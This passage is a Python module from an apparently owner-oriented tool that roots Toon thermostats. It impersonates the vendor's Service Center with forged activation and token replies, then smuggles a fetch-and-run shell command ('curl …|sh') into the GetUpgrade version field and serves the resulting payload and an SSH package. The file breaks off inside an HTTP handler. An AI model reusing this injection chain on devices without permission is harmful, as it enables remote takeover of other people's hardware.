"""HTTP-servers voor het fake Service Center (31080) en payload-distributie."""

from __future__ import annotations

import io
import json
import os
import re
import tarfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Callable

import requests

from toon_root.dns_server import INTERCEPT_DOMAIN, SHORT_PAYLOAD_DOMAIN, is_toon_telemetry_domain
from toon_root.protocol import (
    make_activation_info_response,
    make_check_firmware,
    make_register_response,
    make_token_body,
    make_upgrade_response,
    parse_get_upgrade_details,
)

MAX_REQUEST_BODY_BYTES = 1_048_576  # 1 MiB
PAYLOAD_BASE_URL_TOKEN = "__PAYLOAD_BASE_URL__"
ASSETS_DIR = Path(__file__).resolve().parent / "assets"
CACHE_DIR = Path(os.path.expanduser("~")) / ".toon_root_cache"
RESOURCE_ZIP_RE = re.compile(r"^resources-(qb2|nxt)-\d+\.\d+\.\d+\.zip$")
RESOURCE_UPSTREAM_BASE = "https://raw.githubusercontent.com/ToonSoftwareCollective/resourcefiles/main"
BUNDLED_ASSETS: dict[str, str] = {
    "dropbear_2014.66-r0_cortexa9hf-vfp-neon.ipk": "application/octet-stream",
    "dropbear_2015.71-r0_qb2.ipk": "application/octet-stream",
    "toon_apply_root.sh": "text/x-shellscript; charset=utf-8",
    "tsc_helper.sh": "text/x-shellscript; charset=utf-8",
    "toonstore.tar.gz": "application/gzip",
    "toonstore-version.txt": "text/plain; charset=utf-8",
    "freetoon.tar.gz": "application/gzip",
    "freetoon-version.txt": "text/plain; charset=utf-8",
    "retoon.tar.gz": "application/gzip",
    "retoon-version.txt": "text/plain; charset=utf-8",
    "cacert.pem": "application/x-pem-file",
}

EXTRA_APP_REPOS: dict[str, tuple[str, str]] = {
    "freetoon": ("ToonSoftwareCollective", "freetoon"),
    "retoon": ("ToonSoftwareCollective", "ReToon"),
}

BUNDLED_EXTRA_APP_META: dict[str, tuple[str, str]] = {
    "freetoon": ("1.0.9", "2026-11-24"),
    "retoon": ("1.0.18", "2026-11-17"),
}

REQUIRED_EXTRA_APP_FILES: dict[str, tuple[str, ...]] = {
    "freetoon": ("FreetoonApp.qml", "freetoon.sh"),
    "retoon": ("RetoonApp.qml", "retoon.sh"),
}

MAX_EXTRA_APP_BYTES = 20 * 1024 * 1024
_EXTRA_APP_CACHE_LOCK = threading.Lock()
_EXTRA_APP_FETCH_LOCK = threading.Lock()


def _atomic_write_bytes(dest: Path, data: bytes) -> None:
    dest.parent.mkdir(parents=True, exist_ok=True)
    tmp_path = dest.with_name(f"{dest.name}.tmp")
    tmp_path.write_bytes(data)
    tmp_path.replace(dest)


def _is_safe_tar_path(member_name: str) -> bool:
    if not member_name or member_name.startswith(("/", "\\")) or ":" in member_name.split("/", 1)[0]:
        return False
    parts = member_name.replace("\\", "/").split("/")
    return ".." not in parts


def _clear_extra_app_cache(app_name: str) -> None:
    for suffix in ("-latest.json", "-latest.tar.gz"):
        try:
            (CACHE_DIR / f"{app_name}{suffix}").unlink(missing_ok=True)
        except OSError:
            pass


def _validate_extra_app_tar_bytes(app_name: str, data: bytes) -> None:
    if not data or len(data) > MAX_EXTRA_APP_BYTES or not data.startswith(b"\x1f\x8b"):
        raise ValueError(f"Ongeldig gzip-archief voor {app_name}")
    required = set(REQUIRED_EXTRA_APP_FILES.get(app_name, ()))
    found_files: set[str] = set()
    with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as tf:
        for member in tf.getmembers():
            if not _is_safe_tar_path(member.name):
                raise ValueError(f"Onveilig pad in {app_name}-archief: {member.name}")
            if member.isfile():
                rel_base = member.name.rsplit("/", 1)[-1]
                found_files.add(rel_base)
    missing = sorted(required - found_files)
    if missing:
        raise ValueError(f"Ontbrekende kernbestanden in {app_name}-archief: {', '.join(missing)}")


def get_bundled_extra_app_info(app_name: str) -> dict[str, str]:
    """Geef versie en datum van de lokaal gebundelde FreeToon/ReToon-app terug."""
    default_ver, default_date = BUNDLED_EXTRA_APP_META.get(app_name, ("onbekend", "onbekend"))
    ver_file = ASSETS_DIR / f"{app_name}-version.txt"
    ver = default_ver
    if ver_file.is_file():
        try:
            txt = ver_file.read_text(encoding="utf-8", errors="replace").strip()
            if txt:
                ver = txt
        except OSError:
            pass
    return {"app": app_name, "version": ver, "date": default_date, "source": "bundled"}


def _read_cached_extra_app_meta(app_name: str, *, verify_archive: bool = True) -> dict[str, str] | None:
    meta_file = CACHE_DIR / f"{app_name}-latest.json"
    tar_file = CACHE_DIR / f"{app_name}-latest.tar.gz"
    with _EXTRA_APP_CACHE_LOCK:
        if not (meta_file.is_file() and tar_file.is_file()):
            return None
        try:
            tar_bytes = tar_file.read_bytes()
            if verify_archive:
                _validate_extra_app_tar_bytes(app_name, tar_bytes)
            elif len(tar_bytes) <= 0:
                raise ValueError("Leeg archief")
            data = json.loads(meta_file.read_text(encoding="utf-8"))
        except (OSError, ValueError, tarfile.TarError):
            _clear_extra_app_cache(app_name)
            return None
    if not isinstance(data, dict):
        return None
    version = str(data.get("version") or "").strip()
    date_str = str(data.get("date") or "onbekend").strip()
    if not version:
        return None
    return {
        "app": app_name,
        "version": version,
        "date": date_str,
        "source": str(data.get("source") or "cache"),
    }


def get_extra_app_info(app_name: str, prefer_latest: bool = True) -> dict[str, str]:
    """Geef de actieve versie/datum/bron voor FreeToon of ReToon terug zonder netwerkcall."""
    if prefer_latest:
        cached = _read_cached_extra_app_meta(app_name, verify_archive=True)
        if cached is not None:
            return cached
    return get_bundled_extra_app_info(app_name)


def _repack_app_tarball(raw_targz: bytes, *, app_name: str, strip_img: bool) -> bytes:
    """Herpak een GitHub tarball veilig (padcontrole, 0755 op .sh/.dirs, evt. zonder img/)."""
    if not raw_targz or len(raw_targz) > 150 * 1024 * 1024 or not raw_targz.startswith(b"\x1f\x8b"):
        raise ValueError("Download is geen geldig .tar.gz-archief")
    out_buf = io.BytesIO()
    with tarfile.open(fileobj=io.BytesIO(raw_targz), mode="r:gz") as src:
        with tarfile.open(fileobj=out_buf, mode="w:gz") as dst:
            for member in src.getmembers():
                if not _is_safe_tar_path(member.name):
                    raise ValueError(f"Onveilig pad in gedownload archief: {member.name}")
                parts = member.name.split("/", 1)
                rel = parts[1] if len(parts) > 1 else ""
                if strip_img and (rel == "img" or rel.startswith("img/")):
                    continue
                if member.isfile():
                    extracted = src.extractfile(member)
                    payload = extracted.read() if extracted is not None else b""
                    info = tarfile.TarInfo(member.name)
                    info.type = member.type
                    info.mode = 0o755 if member.name.endswith(".sh") else 0o644
                    info.size = len(payload)
                    dst.addfile(info, io.BytesIO(payload))
                elif member.isdir():
                    info = tarfile.TarInfo(member.name)
                    info.type = tarfile.DIRTYPE
                    info.mode = 0o755
                    dst.addfile(info)
    repacked = out_buf.getvalue()
    _validate_extra_app_tar_bytes(app_name, repacked)
    return repacked


def _format_github_error(exc: Exception) -> str:
    if isinstance(exc, requests.Timeout):
        return "Time-out bij verbinden met GitHub"
    if isinstance(exc, requests.ConnectionError):
        return "Geen verbinding met GitHub (offline of DNS geblokkeerd)"
    if isinstance(exc, requests.HTTPError) and exc.response is not None:
        code = exc.response.status_code
        if code in (403, 429):
            return f"GitHub API rate-limit bereikt (HTTP {code})"
        return f"GitHub HTTP-fout {code}"
    return str(exc)


def fetch_latest_extra_app(app_name: str, timeout: float = 15.0) -> tuple[bool, dict[str, str], str]:
    """Haal de nieuwste release (incl. pre-release zoals ReToon) op van GitHub en cache deze."""
    if app_name not in EXTRA_APP_REPOS:
        raise ValueError(f"Onbekende extra app: {app_name}")
    owner, repo = EXTRA_APP_REPOS[app_name]
    headers = {
        "User-Agent": "toon-root-windows",
        "Accept": "application/vnd.github+json",
    }
    with _EXTRA_APP_FETCH_LOCK:
        try:
            rel_resp = requests.get(
                f"https://api.github.com/repos/{owner}/{repo}/releases?per_page=5",
                headers=headers,
                timeout=timeout,
            )
            rel_resp.raise_for_status()
            releases = rel_resp.json()
            if not isinstance(releases, list):
                raise ValueError("Onverwachte GitHub releases response")
            chosen = next((r for r in releases if isinstance(r, dict) and not r.get("draft")), None)
            if chosen is None:
                raise ValueError("Geen release gevonden")

            tag = str(chosen.get("tag_name") or "").strip()
            if not tag:
                raise ValueError("Release mist tag_name")
            pub_raw = str(chosen.get("published_at") or chosen.get("created_at") or "").strip()
            pub_date = pub_raw[:10] if len(pub_raw) >= 10 else "onbekend"
            tar_url = str(chosen.get("tarball_url") or f"https://api.github.com/repos/{owner}/{repo}/tarball/{tag}")

            existing = _read_cached_extra_app_meta(app_name, verify_archive=True)
            if existing and existing.get("version") == tag and existing.get("date") == pub_date:
                meta = {
                    "app": app_name,
                    "version": tag,
                    "date": pub_date,
                    "source": "online",
                }
                with _EXTRA_APP_CACHE_LOCK:
                    _atomic_write_bytes(
                        CACHE_DIR / f"{app_name}-latest.json",
                        json.dumps({**meta, "fetched_at": int(time.time())}, indent=2).encode("utf-8"),
                    )
                return True, meta, f"{app_name} v{tag} ({pub_date}) is actueel"

            tar_timeout = timeout if timeout <= 5.0 else max(timeout, 25.0)
            tar_resp = requests.get(tar_url, headers=headers, timeout=tar_timeout)
            tar_resp.raise_for_status()
            repacked = _repack_app_tarball(
                tar_resp.content,
                app_name=app_name,
                strip_img=(app_name == "retoon"),
            )

            meta = {
                "app": app_name,
                "version": tag,
                "date": pub_date,
                "source": "online",
            }
            with _EXTRA_APP_CACHE_LOCK:
                _atomic_write_bytes(CACHE_DIR / f"{app_name}-latest.tar.gz", repacked)
                _atomic_write_bytes(
                    CACHE_DIR / f"{app_name}-latest.json",
                    json.dumps({**meta, "fetched_at": int(time.time())}, indent=2).encode("utf-8"),
                )
            return True, meta, f"{app_name} v{tag} ({pub_date}) opgehaald van GitHub"
        except Exception as exc:
            fallback = get_extra_app_info(app_name, prefer_latest=True)
            reason = _format_github_error(exc)
            return (
                False,
                fallback,
                f"Nieuwste {app_name} ophalen mislukt ({reason}); fallback: v{fallback['version']} ({fallback['date']}, {fallback['source']})",
            )


class _ReusableDaemonHTTPServer(ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True


class ToonRootRuntime:
    """Beheert de fake Service Center HTTP-server (31080) en payload HTTP-server."""

    def __init__(
        self,
        laptop_ip: str,
        payload_port: int,
        payload_cmd: str,
        log_fn: Callable[[str], None],
        status_fn: Callable[[str], None],
        on_event_fn: Callable[[str, str], None] | None = None,
        listen_ip: str = "0.0.0.0",
        service_center_port: int = 31080,
        payload_listen_ip: str | None = None,
        prefer_latest_extra_apps: bool = True,
        inject_host: str = SHORT_PAYLOAD_DOMAIN,
    ):
        self.laptop_ip = laptop_ip
        self.payload_port = int(payload_port)
        self.payload_cmd = payload_cmd
        self.listen_ip = listen_ip
        self.payload_listen_ip = payload_listen_ip or listen_ip
        self.service_center_port = int(service_center_port)
        self.prefer_latest_extra_apps = bool(prefer_latest_extra_apps)
        self.inject_host = (inject_host or SHORT_PAYLOAD_DOMAIN).strip()
        self.log = log_fn
        self.set_status = status_fn
        self.on_event = on_event_fn

        self._lock = threading.Lock()
        self._commonname = ""
        self._detected_arch = ""
        self._detected_ver = ""
        self._dpc_subscriptions_seen = False
        self._payload_delivered = False
        self._upgrade_sent = False
        self._check_fw_sent = False
        self._fetched_extra_apps: set[str] = set()
        self._sc_server: ThreadingHTTPServer | None = None
        self._pl_server: ThreadingHTTPServer | None = None
        self._sc_thread: threading.Thread | None = None
        self._pl_thread: threading.Thread | None = None

    def set_prefer_latest_extra_apps(self, prefer: bool) -> None:
        """Schakel tussen nieuwste GitHub-release (met fallback) of direct gebundeld."""
        with self._lock:
            self.prefer_latest_extra_apps = bool(prefer)

    @property
    def _shares_sc_port(self) -> bool:
        return self.payload_port > 0 and self.payload_port == self.service_center_port

    @property
    def is_running(self) -> bool:
        with self._lock:
            if self._sc_server is None:
                return False
            if self._shares_sc_port:
                return True
            return self._pl_server is not None

    def update_payload_cmd(self, payload_cmd: str) -> None:
        """Werk het payload-script live bij terwijl de server draait."""
        with self._lock:
            self.payload_cmd = payload_cmd

    def reset_payload_tracking(self) -> None:
        """Reset payload_delivered zodat een nieuwe run (bijv. na Test-payload) opnieuw bewaakt wordt."""
        with self._lock:
            self._payload_delivered = False

    @property
    def commonname(self) -> str:
        with self._lock:
            return self._commonname

    @property
    def detected_arch(self) -> str:
        with self._lock:
            return self._detected_arch

    @property
    def detected_ver(self) -> str:
        with self._lock:
            return self._detected_ver

    @property
    def dpc_subscriptions_seen(self) -> bool:
        with self._lock:
            return self._dpc_subscriptions_seen

    @property
    def payload_delivered(self) -> bool:
        with self._lock:
            return self._payload_delivered

    @property
    def upgrade_sent(self) -> bool:
        with self._lock:
            return self._upgrade_sent

    @property
    def bound_sc_port(self) -> int | None:
        with self._lock:
            return self._sc_server.server_port if self._sc_server else None

    @property
    def bound_payload_port(self) -> int | None:
        with self._lock:
            if self._pl_server is not None:
                return self._pl_server.server_port
            if self._shares_sc_port and self._sc_server is not None:
                return self._sc_server.server_port
            return None

    def _emit_event(self, event_name: str, detail: str = "") -> None:
        if self.on_event is not None:
            self.on_event(event_name, detail)

    def _update_commonname(self, cn: str) -> str:
        with self._lock:
            if cn:
                self._commonname = cn
            return self._commonname

    def _mark_upgrade_sent(self) -> None:
        with self._lock:
            self._upgrade_sent = True

    def _mark_payload_delivered(self) -> None:
        with self._lock:
            self._payload_delivered = True

    def dispatch_service_center(
        self,
        method: str,
        path: str,
        body: str,
        client_ip: str,
        is_selftest: bool = False,
        user_agent: str = "",
        host_header: str = "",
    ) -> tuple[int, str, bytes]:
        """Verwerk een Service Center HTTP-request en retourneer (status_code, content_type, body)."""
        if method == "GET":
            if "device-token-service" in path:
                if not is_selftest:
                    self.log(f"31080 GET {path} -> fake JWT")
                    self._emit_event("token_requested", client_ip)
                return 200, "application/json", make_token_body().encode("utf-8")
            if "/subscriptions" in path and not is_selftest:
                with self._lock:
                    self._dpc_subscriptions_seen = True
            if not is_selftest:
                self.log(f"31080 GET {path} -> 200 {{}}")
            return 200, "application/json", b"{}"

        if method == "PUT":
            if not is_selftest:
                self.log(f"31080 PUT {path} -> 200 {{}}")
            return 200, "application/json", b"{}"

        if method == "DELETE":
            if not is_selftest:
                self.log(f"31080 DELETE {path} -> 200")
            return 200, "application/octet-stream", b""

        # POST
        if "device-token-service" in path:
            if not is_selftest:
                self.log(f"31080 POST {path} -> token refresh")
                self._emit_event("token_requested", client_ip)
            return 200, "application/json", make_token_body().encode("utf-8")

        details = parse_get_upgrade_details(body)
        parsed_cn = details["commonname"]
        rid = details["requestid"]
        action = details["action"]
        cn = parsed_cn if is_selftest else self._update_commonname(parsed_cn)
        effective_payload_port = self.bound_payload_port or self.payload_port

        if "getInformationForActivationCode" in body:
            resp = make_activation_info_response(cn, rid, dest_uuid=details["uuid"] or None).encode("utf-8")
            if not is_selftest:
                self.log("31080 ACTIVATIE: getInformationForActivationCode -> Success")
                self._emit_event("activation_info", cn or client_ip)
            return 200, "application/xml; charset=utf-8", resp

        if "RegisterQuby" in body:
            resp = make_register_response(cn, rid, dest_uuid=details["uuid"] or None).encode("utf-8")
            if not is_selftest:
                self.log("31080 ACTIVATIE: RegisterQuby -> Success (herstart Toon indien nodig)")
                self._emit_event("register_quby", cn or client_ip)
            return 200, "application/xml; charset=utf-8", resp

        if "GetUpgrade" in body:
            resp = make_upgrade_response(
                cn,
                rid,
                self.laptop_ip,
                effective_payload_port,
                dest_uuid=details["uuid"] or None,
                inject_host=self.inject_host,
            ).encode("utf-8")
            if not is_selftest:
                self._mark_upgrade_sent()
                with self._lock:
                    if details["arch"]:
                        self._detected_arch = details["arch"]
                    if details["ver"]:
                        self._detected_ver = details["ver"]
                meta_parts = [
                    f"cn={cn or '?'}",
                    f"arch={details['arch'] or '?'}",
                    f"flav={details['flav'] or '?'}",
                    f"ver={details['ver'] or '?'}",
                    f"rid={rid}",
                    f"uuid={details['uuid'] or '?'}",
                ]
                if user_agent:
                    meta_parts.append(f"ua={user_agent}")
                if host_header:
                    meta_parts.append(f"host={host_header}")
                inject_target = (
                    self.inject_host
                    if int(effective_payload_port) == 80
                    else f"{self.inject_host}:{effective_payload_port}"
                )
                inject_cmd = f"7.;curl {inject_target}|sh;;"
                inject_len = len(inject_cmd)
                self.log(
                    f"31080 >>> GetUpgrade ontvangen ({', '.join(meta_parts)}) -> "
                    f"commando: {inject_cmd} ({inject_len} tekens)"
                )
                if inject_len > 16:
                    self.log(
                        f"[LET OP] GetUpgrade <Ver>-string is {inject_len} tekens (>16); "
                        "op buffer-beperkte firmware (4.9.x) is poort 80 vereist voor 16 tekens (7.;curl r.t|sh;;)."
                    )
                ver_str = details["ver"]
                self.set_status("GetUpgrade verstuurd — wacht tot Toon payload ophaalt...")
                self._emit_event("upgrade_sent", cn or client_ip)
                if ver_str and re.match(r"^5\.\d+\.100$", ver_str):
                    self.log(
                        f"[LET OP] Toon meldt firmware {ver_str} (AWS IoT / testgroep) — "
                        "op deze versie werkt de GetUpgrade-injectie meestal niet; voer eerst factory recovery naar 4.9.x uit."
                    )
                    self._emit_event("firmware_warning", f"{details['arch'] or 'nxt'}|{ver_str}")
            return 200, "application/xml; charset=utf-8", resp

        if "action class" in body or "<u:" in body or action != "unknown":
            with self._lock:
                should_nudge_fw = (
                    not is_selftest
                    and not self._upgrade_sent
                    and not self._check_fw_sent
                    and action not in ("getFriendRequests", "getSubscriptions")
                )
                if should_nudge_fw:
                    self._check_fw_sent = True
            if should_nudge_fw:
                resp = make_check_firmware(cn).encode("utf-8")
                self.log(f"31080 Boxtalk ({action}, cn={cn or '?'}, rid={rid}) -> CheckFirmwareUpdate 99.99.99")
                self._emit_event("boxtalk", action)
                return 200, "application/xml; charset=utf-8", resp
            if not is_selftest:
                snippet = " ".join(body.split())[:160]
                self.log(
                    f"31080 Boxtalk ({action}, cn={cn or '?'}, rid={rid}, path={path}) -> 200 OK"
                    + (f" [{snippet}]" if action == "unknown" and snippet else "")
                )
                self._emit_event("boxtalk", action)
            return 200, "text/plain; charset=utf-8", b""

        if not is_selftest:
            snippet = " ".join(body.split())[:160]
            self.log(f"31080 POST {path} -> 200 {{}}" + (f" [{snippet}]" if snippet else ""))
        return 200, "application/json", b"{}"

    def render_payload_script(self) -> str:
        """Normaliseer regeleindes naar Unix LF en vul de actieve payload-URL in."""
        with self._lock:
            raw_cmd = self.payload_cmd
            if self._pl_server is not None:
                port_used = self._pl_server.server_port
            elif self._shares_sc_port and self._sc_server is not None:
                port_used = self._sc_server.server_port
            else:
                port_used = self.payload_port
            host = "1.0.0.1" if self.inject_host == "1.1" else self.laptop_ip
        base_url = f"http://{host}" if int(port_used) == 80 else f"http://{host}:{port_used}"
        normalized = raw_cmd.replace("\r\n", "\n").replace("\r", "\n").rstrip()
        return normalized.replace(PAYLOAD_BASE_URL_TOKEN, base_url) + "\n"

    def _resolve_or_cache_resource_zip(self, asset_name: str) -> bytes | None:
        """Zoek resources-<arch>-<ver>.zip lokaal (assets/cache) of haal eenmalig op via laptop."""
        for base_dir in (ASSETS_DIR, CACHE_DIR):
            candidate = base_dir / asset_name
            if candidate.is_file():
                try:
                    return candidate.read_bytes()
                except OSError:
                    pass

        try:
            resp = requests.get(f"{RESOURCE_UPSTREAM_BASE}/{asset_name}", timeout=6.0)
            if resp.status_code == 200 and resp.content.startswith(b"PK"):
                try:
                    CACHE_DIR.mkdir(parents=True, exist_ok=True)
                    tmp_path = CACHE_DIR / f"{asset_name}.tmp"
                    tmp_path.write_bytes(resp.content)
                    tmp_path.replace(CACHE_DIR / asset_name)
                except OSError:
                    pass
                self.log(f"Firmware-resource lokaal gecachet op laptop: {asset_name}")
                return resp.content
        except requests.RequestException:
            pass
        return None

    def _resolve_extra_app_asset(self, asset_name: str) -> tuple[str, bytes] | None:
        """Lever FreeToon/ReToon tarball & version.txt vanaf nieuwste cache/online of gebundeld."""
        app_name: str | None = None
        is_version_txt = False
        for candidate in EXTRA_APP_REPOS:
            if asset_name == f"{candidate}-version.txt":
                app_name = candidate
                is_version_txt = True
                break
            if asset_name == f"{candidate}.tar.gz":
                app_name = candidate
                break
        if app_name is None:
            return None

        with self._lock:
            prefer_latest = self.prefer_latest_extra_apps
            already_checked = app_name in self._fetched_extra_apps
            if prefer_latest and not already_checked:
                self._fetched_extra_apps.add(app_name)

        if prefer_latest:
            if not already_checked:
                ok, _meta, msg = fetch_latest_extra_app(app_name, timeout=2.0)
                self.log(msg if ok else f"[Fallback] {msg}")
            cached_meta = _read_cached_extra_app_meta(app_name, verify_archive=True)
            cached_tar = CACHE_DIR / f"{app_name}-latest.tar.gz"
            if cached_meta is not None and cached_tar.is_file():
                if is_version_txt:
                    return "text/plain; charset=utf-8", (cached_meta["version"] + "\n").encode("utf-8")
                try:
                    data = cached_tar.read_bytes()
                    _validate_extra_app_tar_bytes(app_name, data)
                    self.log(
                        f"Levert {app_name} v{cached_meta['version']} ({cached_meta['date']}, {cached_meta['source']})"
                    )
                    return "application/gzip", data
                except (OSError, ValueError, tarfile.TarError) as exc:
                    _clear_extra_app_cache(app_name)
                    self.log(f"[Fallback] Gecachete {app_name} ongeldig ({exc}); schakelt terug naar gebundeld.")

        bundled_meta = get_bundled_extra_app_info(app_name)
        bundled_path = ASSETS_DIR / asset_name
        if bundled_path.is_file():
            try:
                data = bundled_path.read_bytes()
                if not is_version_txt:
                    self.log(
                        f"Levert {app_name} v{bundled_meta['version']} ({bundled_meta['date']}, gebundeld)"
                    )
                ctype = "text/plain; charset=utf-8" if is_version_txt else "application/gzip"
                return ctype, data
            except OSError:
                pass
        return None

    def build_payload_response(self, path: str, host_header: str = "") -> tuple[int, str, bytes, str | None]:
        """Bouw HTTP-response voor /payload.sh of lokaal gebundelde /assets/* bestanden."""
        clean_path = (path or "/").split("?", 1)[0]
        host_only = (host_header or "").split(":", 1)[0].strip().rstrip(".").lower()
        if clean_path in ("", "/") and host_only and (
            host_only == INTERCEPT_DOMAIN or is_toon_telemetry_domain(host_only)
        ):
            return 404, "text/plain; charset=utf-8", b"Not Found", "__ignored__"
        if clean_path.startswith("/assets/"):
            asset_name = clean_path[len("/assets/") :]
            if RESOURCE_ZIP_RE.match(asset_name):
                zip_bytes = self._resolve_or_cache_resource_zip(asset_name)
                if zip_bytes is None:
                    return 404, "text/plain; charset=utf-8", b"Resource ZIP Not Found", asset_name
                return 200, "application/zip", zip_bytes, asset_name

            extra_res = self._resolve_extra_app_asset(asset_name)
            if extra_res is not None:
                ctype, data = extra_res
                return 200, ctype, data, asset_name

            ctype = BUNDLED_ASSETS.get(asset_name)
            asset_path = ASSETS_DIR / asset_name
            if not ctype or not asset_path.is_file():
                return 404, "text/plain; charset=utf-8", b"Asset Not Found", asset_name
            try:
                data = asset_path.read_bytes()
            except OSError:
                return 500, "text/plain; charset=utf-8", b"Asset Read Error", asset_name
            if asset_name.endswith(".sh"):
                text = data.decode("utf-8", errors="replace").replace("\r\n", "\n").replace("\r", "\n")
                data = text.encode("utf-8")
            return 200, ctype, data, asset_name

        if clean_path in ("", "/", "/payload.sh"):
            script_body = self.render_payload_script().encode("utf-8")
            return 200, "text/x-shellscript; charset=utf-8", script_body, None

        return 404, "text/plain; charset=utf-8", b"Not Found", "__ignored__"

    def record_payload_delivery(
        self,
        path: str,
        client_ip: str,
        asset_name: str | None,
        status_code: int,
        is_selftest: bool = False,
        user_agent: str = "",
        host_header: str = "",
        listen_port: int | None = None,
    ) -> None:
        """Log payload- of asset-download en werk runtime-events bij."""
        if is_selftest or asset_name == "__ignored__":
            return
        port_used = listen_port or self.bound_payload_port or self.payload_port
        if asset_name is not None:
            if status_code == 200:
                self.log(f"PAYLOAD-ASSET ({port_used}) geleverd aan {client_ip}: {asset_name}")
                self._emit_event("asset_delivered", f"{client_ip}|{asset_name}")
            else:
                self.log(f"PAYLOAD-ASSET ({port_used}) onbekend verzoek ({status_code}) van {client_ip}: {path}")
            return

        clean_path = (path or "/").split("?", 1)[0]
        if clean_path in ("", "/", "/payload.sh") and user_agent.startswith("Mozilla/"):
            self.log(
                f"PAYLOAD-TEST ({port_used}) handmatige browser-check vanaf {client_ip} op {path} "
                f"(ua={user_agent[:60]}) — genegeerd voor Toon-status."
            )
            return

        self._mark_payload_delivered()
        extra = ", ".join(p for p in (f"ua={user_agent}" if user_agent else "", f"host={host_header}" if host_header else "") if p)
        self.log(
            f"PAYLOAD ({port_used}) geleverd aan {client_ip} op {path}!"
            + (f" ({extra})" if extra else "")
        )
        self.set_status(f"Payload geleverd aan {client_ip}! Wacht op /rsrc/log of verbind met SSH.")
        self._emit_event("payload_delivered", client_ip)

    def dispatch_payload(
        self,
        path: str,
        client_ip: str,
        is_selftest: bool = False,
    ) -> tuple[int, str, bytes]:
        """Retourneer de payload- of asset-response en registreer de levering."""
        code, ctype, data, asset_name = self.build_payload_response(path)
        self.record_payload_delivery(path, client_ip, asset_name, code, is_selftest=is_selftest)
        return code, ctype, data

    @staticmethod
    def validate_content_length(raw_len: str | None) -> tuple[bool, int, int, bytes]:
        """Valideer HTTP Content-Length. Retourneert (ok, length, error_code, error_msg)."""
        if raw_len is None or not raw_len.strip():
            return True, 0, 200, b""
        try:
            length = int(raw_len.strip())
        except ValueError:
            return False, 0, 400, b"Invalid Content-Length"
        if length < 0:
            return False, 0, 400, b"Negative Content-Length"
        if length > MAX_REQUEST_BODY_BYTES:
            return False, 0, 413, b"Payload Too Large"
        return True, length, 200, b""

    def start(self) -> None:
        with self._lock:
            if self._sc_server is not None or self._pl_server is not None:
                return

        runtime = self

        def _serve_payload_get(handler: BaseHTTPRequestHandler) -> None:
            is_selftest = handler.headers.get("X-Toon-SelfTest") == "1"
            ua = (handler.headers.get("User-Agent") or "").strip()
            host_hdr = (handler.headers.get("Host") or "").strip()
            srv_port = getattr(handler.server, "server_port", None)
            code, ctype, data, asset_name = runtime.build_payload_response(handler.path, host_header=host_hdr)
            try:
                handler.send_response(code)
                handler.send_header("Content-Type", ctype)
                handler.send_header("Content-Length", str(len(data)))
                handler.send_header("Connection", "close")
                handler.end_headers()
                handler.wfile.write(data)
                handler.wfile.flush()
            except (BrokenPipeError, ConnectionResetError, OSError) as exc:
                runtime.log(f"PAYLOAD verzendfout naar {handler.client_address[0]} ({handler.path}): {exc}")
                return

            runtime.record_payload_delivery(
                handler.path,
                handler.client_address[0],
                asset_name,
                code,
                is_selftest=is_selftest,
                user_agent=ua,
                host_header=host_hdr,
                listen_port=srv_port,
            )

        class ServiceCenterHandler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, format, *args):
                pass

            def setup(self):
                super().setup()
                self.connection.settimeout(10.0)

            def _read_chunked_body(self) -> tuple[bool, str]:
                chunks: list[bytes] = []
                total = 0
                try:
                    while True:
                        size_line = self.rfile.readline(1024)
                        if not size_line:
                            return False, ""
                        raw_size = size_line.split(b";", 1)[0].strip()
                        try:
                            chunk_size = int(raw_size, 16)
                        except ValueError:
                            self._send_bytes(400, "text/plain; charset=utf-8", b"Invalid chunk size")
                            return False, ""
                        if chunk_size < 0:
                            self._send_bytes(400, "text/plain; charset=utf-8", b"Negative chunk size")
                            return False, ""
                        if chunk_size == 0:
                            while True:
                                trailer = self.rfile.readline(1024)
                                if not trailer or trailer in (b"\r\n", b"\n"):
                                    break
                            break
                        if total + chunk_size > MAX_REQUEST_BODY_BYTES:
                            self._send_bytes(413, "text/plain; charset=utf-8", b"Payload Too Large")
                            return False, ""
                        chunk = self.rfile.read(chunk_size)
                        if len(chunk) < chunk_size:
                            return False, ""
                        chunks.append(chunk)
                        total += chunk_size
                        self.rfile.readline(8)
                except OSError:
                    return False, ""
                return True, b"".join(chunks).decode("utf-8", errors="replace")

            def _read_body(self) -> tuple[bool, str]:
                te = (self.headers.get("Transfer-Encoding") or "").lower()
                if "chunked" in te:
                    return self._read_chunked_body()
                ok, length, err_code, err_msg = runtime.validate_content_length(
                    self.headers.get("Content-Length")
                )
                if not ok:
                    runtime.log(
                        f"31080 HTTP fout ({err_code}) van {self.client_address[0]} op {self.path}: "
                        f"Content-Length={self.headers.get('Content-Length')!r}"
                    )
                    self._send_bytes(err_code, "text/plain; charset=utf-8", err_msg)
                    return False, ""
                if length == 0:
                    return True, ""
                try:
                    data = self.rfile.read(length)
                except OSError as exc:
                    runtime.log(f"31080 HTTP leesfout van {self.client_address[0]} op {self.path}: {exc}")
                    return False, ""
                return True, data.decode("utf-8", errors="replace")

            def _send_bytes(self, code: int, ctype: str, data: bytes) -> None:
                try:
                    self.send_response(code)
                    self.send_header("Content-Type", ctype)
                    self.send_header("Content-Length", str(len(data)))
                    self.send_header("Connection", "close")
                    self.end_headers()
                    if data:
                        self.wfile.write(data)
                    self.wfile.flush()
                except (BrokenPipeError, ConnectionResetError, OSError):
                    pass

            def do_GET(self):
                clean_path = (self.path or "/").split("?", 1)[0]
                norm_path = clean_path.rstrip("/") or "/"
                is_selftest = self.headers.get("X-Toon-SelfTest") == "1"
                raw_ua = (self.headers.get("User-Agent") or "").strip()
                user_agent = raw_ua.lower()
                host_hdr = (self.headers.get("Host") or "").strip()
                if (
                    norm_path == "/payload.sh"
                    or clean_path.startswith("/assets/")
                    or (
                        norm_path == "/"
                        and not is_selftest
                        and (not user_agent or user_agent.startswith(("curl/", "wget/", "libcurl/", "busybox")))
                    )
                ):
                    _serve_payload_get(self)
                    return
                code, ctype, data = runtime.dispatch_service_center(
                    "GET",
                    self.path,
                    "",
                    self.client_address[0],
                    is_selftest=is_selftest,
                    user_agent=raw_ua,
                    host_header=host_hdr,
                )
                self._send_bytes(code, ctype, data)

            def do_PUT(self):
                is_selftest = self.headers.get("X-Toon-SelfTest") == "1"
                ok, body = self._read_body()
                if not ok:
                    return
                code, ctype, data = runtime.dispatch_service_center(
                    "PUT",
                    self.path,
                    body,
